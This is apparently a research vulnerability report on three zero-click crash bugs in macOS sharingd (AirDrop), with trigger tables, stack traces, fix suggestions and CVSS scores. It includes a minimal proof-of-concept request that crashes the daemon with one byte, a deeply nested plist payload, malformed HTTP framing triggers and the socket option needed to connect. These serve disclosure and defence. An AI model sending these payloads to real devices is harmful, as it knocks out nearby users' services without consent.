# Vulnerability Report: Remote Zero-Click Crashes in macOS sharingd (AirDrop)


> **Paper**: *Protocol Prying: Systematic Vulnerability Research in the Apple AirDrop and Android Quick Share Proximity Transfer Protocols*  
> **Venue**: WOOT'26 (20th USENIX WOOT Conference on Offensive Technologies)  
> **Authors**: Arash Ale Ebrahim, Nils Ole Tippenhauer

---

**Date**: 2026-02-14  
**Researcher**: AirFuzz Project  
**Target**: sharingd 2094.30.41.1.5 on macOS 26.2 (Tahoe) build 25C56, ARM64e  
**Protocol**: AirDrop over AWDL (Apple Wireless Direct Link), port 8770, TLS 1.3

---

## Executive Summary

We discovered **three distinct zero-click vulnerability classes** in Apple's `sharingd` daemon,
which handles AirDrop file transfers over AWDL (Wi-Fi Direct). All three are remotely
triggerable with no user interaction, requiring only Wi-Fi proximity (~30m).

| # | Bug | Signal | Minimal Trigger | Severity |
|---|-----|--------|-----------------|----------|
| **V1** | Assertion failure on unknown endpoints | SIGTRAP | `POST /X HTTP/1.1` + 1 byte body | **HIGH** (trivial zero-click DoS) |
| **V2** | Stack overflow via nested XML plist | SIGBUS | 500-level nested `<dict>` to `/Discover` | **MEDIUM** (Foundation-wide DoS) |
| **V3** | Null deref in HTTP/1.1 connection setup | SIGSEGV | Chunked encoding with negative chunk size | **HIGH** (potential RCE) |

All three were discovered by **AirFuzz**, a custom coverage-guided fuzzer targeting
the AirDrop protocol over AWDL.

---

## V1: SIGTRAP — Assertion Failure on Unknown HTTP Endpoints (CWE-617)

### Root Cause

sharingd's HTTPS server on AWDL port 8770 crashes when it receives an HTTP POST
request with a non-empty body to any endpoint it doesn't recognize. The Swift
async request handler hits a force-unwrap (`!`) or precondition failure when
dispatching the request to a route handler that doesn't exist.

### Trigger Conditions (Exhaustively Tested)

| Request | Body | Result |
|---------|------|--------|
| `POST /NotExist` | 1 byte (`A`) | **CRASH** (SIGTRAP) |
| `POST /AAAA` | 1 byte (`A`) | **CRASH** (SIGTRAP) |
| `POST /NotExist` | "Hello World" | **CRASH** (SIGTRAP) |
| `POST /NotExist` | valid bplist | **CRASH** (SIGTRAP) |
| `POST /NotExist` | DER cert data | **CRASH** (SIGTRAP) |
| `POST /NotExist` | CL=0 (empty) | OK |
| `GET /NotExist` | (none) | OK |
| `POST /Discover` | any body | OK (HTTP 200) |
| `POST /Ask` | any body | OK (timeout, no crash) |
| `POST /Upload` | any body | OK |

**Summary**: The crash requires:
1. HTTP POST method (not GET)
2. Any endpoint NOT in the valid set (`/Discover`, `/Ask`, `/Upload`)
3. Non-empty request body (even 1 byte suffices)

### Crash Signature

```
Signal: SIGTRAP (EXC_BREAKPOINT)
Stack:
  _assertionFailure(_:_:file:line:flags:)
  sharingd + 0x51a490
  sharingd + 0x295b8c
  sharingd + 0x40c375
  sharingd + 0x3d47c9
  sharingd + 0x1ce509
  sharingd + 0x3ed161
  sharingd + 0x1ce891
  completeTaskWithClosure
Queue: com.apple.root.default-qos.cooperative
```

### Minimal PoC

```python
# PoC: 1 byte POST to unknown endpoint kills sharingd
POST /X HTTP/1.1\r\n
Host: localhost\r\n
Content-Length: 1\r\n
Connection: close\r\n
\r\n
A
```

**Over TLS 1.3 on AWDL port 8770. See `poc_sigtrap_v2.py` for runnable PoC.**

### Impact

- **Zero-click remote DoS**: Attacker in Wi-Fi proximity sends a single TLS-wrapped HTTP request
- **Trivially exploitable**: The payload is 1 byte — literally any character to any invalid path
- **Repeated crash loop**: Attacker can keep crashing sharingd, exhausting launchd's respawn budget
- **launchd throttling**: After ~5 crashes, launchd delays respawn by 10+ seconds → extended AirDrop outage
- **No authentication required**: AWDL connections use TLS 1.3 but with no client certificate validation

### Reproducing

From .ips crash reports: 18 independent SIGTRAP crashes across 4 fuzzer runs.
Fresh reproduction: Confirmed 6 times in isolation testing (Feb 14, 2026).

### .ips Files

All 18 SIGTRAP `.ips` files from the v18/v18b runs map to this vulnerability:

| File | Date | Queue |
|------|------|-------|
| `sharingd-2026-02-13-234052.ips` | 23:40:52 | `com.apple.root.default-qos.cooperative` |
| `sharingd-2026-02-13-234104.ips` | 23:41:04 | same |
| `sharingd-2026-02-13-234133.ips` | 23:41:33 | same |
| `sharingd-2026-02-13-234139.ips` | 23:41:39 | same |
| `sharingd-2026-02-13-234151.ips` | 23:41:51 | same |
| `sharingd-2026-02-13-234202.ips` | 23:42:02 | same |
| `sharingd-2026-02-13-234216.ips` | 23:42:16 | same |
| `sharingd-2026-02-14-021304.ips` | 02:13:04 | same (fresh repro, Feb 14) |
| + 11 more | 23:40–02:04 | same |

---

## V2: SIGBUS — Stack Overflow via Nested XML Plist (CWE-674)

### Root Cause

Foundation's `XMLPlistScanner.scanDict()` uses recursive descent parsing with no
depth limit. A deeply nested XML property list (500+ nested `<dict>` elements)
exhausts the thread stack, triggering SIGBUS when the stack pointer crosses into
the guard page.

### Trigger

Send an HTTP POST to `/Discover` (valid AirDrop endpoint) with body containing:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "...">
<plist version="1.0">
<dict>
  <key>k0</key><dict>
    <key>k1</key><dict>
      <key>k2</key><dict>
        <!-- ... 500 levels deep ... -->
      </dict>
    </dict>
  </dict>
</dict>
</plist>
```

### Crash Signature

```
Signal: SIGBUS (EXC_BAD_ACCESS / KERN_PROTECTION_FAILURE)
Message: "Thread stack size exceeded due to excessive recursion"
Address: 0x000000016c03f910 (stack guard page)
Stack:
  XMLPlistScanner.PartialMapData.resizeIfNecessary(with:) + 4
  XMLPlistScanner.scanDict() + 80
  XMLPlistScanner.scanDict() + 836    ← recursive ×500
  ...
  PropertyListDecoder._decode<A>(_:from:format:) + 108
  sharingd + 0x518e4c
  sharingd + 0x295b8c  ← same handler as V1
Queue: com.apple.root.default-qos.cooperative
```

### Key Observations

- The crash shares code path with V1 (sharingd offsets `0x295b8c` → `0x40c375`)
- The bug is in **Foundation.framework**, not sharingd-specific
- Affects any Apple application that deserializes untrusted XML plists without depth limits
- Cross-platform: Foundation is used on iOS, macOS, watchOS, tvOS, visionOS
- 500 nesting levels is sufficient; the XML payload is ~15KB

### .ips File

| File | Date | Signal |
|------|------|--------|
| `sharingd-2026-02-14-002318.ips` | 00:23:18 | SIGBUS |

### Reproducing

Single HTTP POST to `/Discover` with generated nested XML. See `poc_sigbus.py`.
Confirmed reproducible 3 times.

---

## V3: SIGSEGV — Null Pointer Dereference in Network.framework (CWE-476)

### Root Cause

The `nw_protocol_http1_connect` function in Network.framework attempts to
dereference a null pointer at offset `+0x300` during HTTP/1.1 connection setup.
This occurs when sharingd processes HTTP requests with conflicting framing
(e.g., `Transfer-Encoding: chunked` with negative chunk size `-1`, or
duplicate `Content-Length` headers).

### Trigger Patterns

1. **Negative chunk size**: `Transfer-Encoding: chunked` with chunk size `-1`
2. **Duplicate Content-Length**: `Content-Length: 285` + `Content-Length: 0`
3. **Content-Length mismatch**: `Content-Length: 1048679` with small actual body

### Crash Signature

```
Signal: SIGSEGV (EXC_BAD_ACCESS / KERN_INVALID_ADDRESS)
Address: 0x0000000000000300
Stack:
  nw_protocol_http1_connect + 848
  nw_endpoint_flow_connect + 3344
  nw_endpoint_flow_setup_protocols + 6436
  -[NWConcrete_nw_endpoint_flow startWithHandler:] + 5624
  nw_endpoint_handler_path_change + 6700
  nw_endpoint_handler_start + 1056
  __nw_connection_start_block_invoke + 1020
Queue: com.apple.network.connection-XX
```

### Exploitability

- The crash at `[NULL + 0x300]` accesses a **struct field at a controlled offset**
- Network.framework uses this pattern: `obj->field_at_0x300`
- If an attacker could map memory at address 0 (e.g., on systems without zero-page
  protection), this becomes a read from controlled memory → potential code execution
- On standard macOS, this is a DoS — the zero page is unmapped
- The bug is in **Network.framework**, not sharingd-specific

### .ips Files

5 crash reports, all identical signature:

| File | Date | Queue |
|------|------|-------|
| `sharingd-2026-02-13-124145.ips` | 12:41:45 | `com.apple.network.connection-41` |
| `sharingd-2026-02-13-124213.ips` | 12:42:13 | `com.apple.network.connection-6` |
| `sharingd-2026-02-13-130632.ips` | 13:06:32 | `com.apple.network.connection-37` |
| `sharingd-2026-02-13-160129.ips` | 16:01:29 | `com.apple.network.connection-33` |
| `sharingd-2026-02-13-162237.ips` | 16:22:37 | `com.apple.network.connection-5` |

### Reproducing

This crash was triggered by AirFuzz's mutation engine (negative chunk sizes and
HTTP framing confusion). Standalone PoC attempted but not yet independently
confirmed due to the race condition nature of the trigger. The null pointer state
depends on specific HTTP parser internal timing. See [CRASH-001 report](CRASH-001-sigsegv-nw-http1-connect.md).

---

## Discovery Methodology

### AirFuzz Fuzzer

All three vulnerabilities were discovered by AirFuzz, a custom coverage-guided
protocol fuzzer with the following characteristics:

- **Target**: sharingd over AWDL (port 8770, IPv6 link-local, TLS 1.3)
- **Coverage**: Virtual coverage via heuristic edge tracking (~950 unique edges)
- **Connection model**: Pooled keep-alive connections (up to 200 reuses per TLS session)
- **Mutation strategies**: Protocol-aware (AirDrop plist, DER certs, HTTP framing)
  plus generic (splice, havoc, memcorrupt, bitflip)
- **Performance**: ~250K+ executions in productive runs
- **AWDL requirement**: `setsockopt(SOL_SOCKET, SO_REUSEPORT)` required for AWDL connections

### Key Discovery: SO_REUSEPORT for AWDL

Connections to sharingd's AWDL listener require the `SO_REUSEPORT` socket option
(value `0x1104` on macOS). Without this, TCP connections to port 8770 time out
even when the listener is active. This undocumented requirement was discovered
during fuzzer development.

### Fuzzer Runs That Produced Crashes

| Run | Duration | Executions | Crashes | Primary Bug |
|-----|----------|------------|---------|-------------|
| v18 | ~2h | ~50K | 1 | SIGTRAP |
| v18b | ~3min | ~5K | 10 | SIGTRAP |
| v18c | ~1h | ~30K | 2 | SIGTRAP |
| v18d | ~2h | ~40K | 3 | SIGTRAP + SIGSEGV |
| v18e | ~8h | ~250K+ | 12 | All three classes |

---

## Affected Components

| Vulnerability | Affected Component | Scope |
|--------------|-------------------|-------|
| V1 (SIGTRAP) | sharingd request routing | macOS AirDrop daemon |
| V2 (SIGBUS) | Foundation.framework `XMLPlistScanner` | **All Apple platforms** |
| V3 (SIGSEGV) | Network.framework `nw_protocol_http1_connect` | **All Apple platforms** |

---

## CVSS Scores

| # | Vector | Score | Rating |
|---|--------|-------|--------|
| **V1** | AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H | **6.5** | Medium |
| **V2** | AV:A/AC:L/PR:N/UI:N/S:C/C:N/I:N/A:H | **6.8** | Medium (scope changed: Foundation-wide) |
| **V3** | AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H | **7.5** | High (potential RCE via null deref) |

Note: All require Adjacent Network (AV:A) because AWDL is limited to Wi-Fi proximity.

---

## Remediation Recommendations

### V1 (SIGTRAP): Return HTTP 404 for Unknown Endpoints
```swift
// Instead of force-unwrapping the route handler:
guard let handler = routes[request.url.path] else {
    return HTTPResponse(status: .notFound)
}
```

### V2 (SIGBUS): Add Recursion Depth Limit to XMLPlistScanner
```swift
// In XMLPlistScanner.scanDict():
guard currentDepth < MAX_PLIST_DEPTH else {
    throw DecodingError.dataCorrupted(...)
}
```

### V3 (SIGSEGV): Validate HTTP Parser State Before Dereference
```c
// In nw_protocol_http1_connect():
if (ctx == NULL) {
    nw_release_assert_fail("http1 connect with NULL context");
    return;
}
```

---

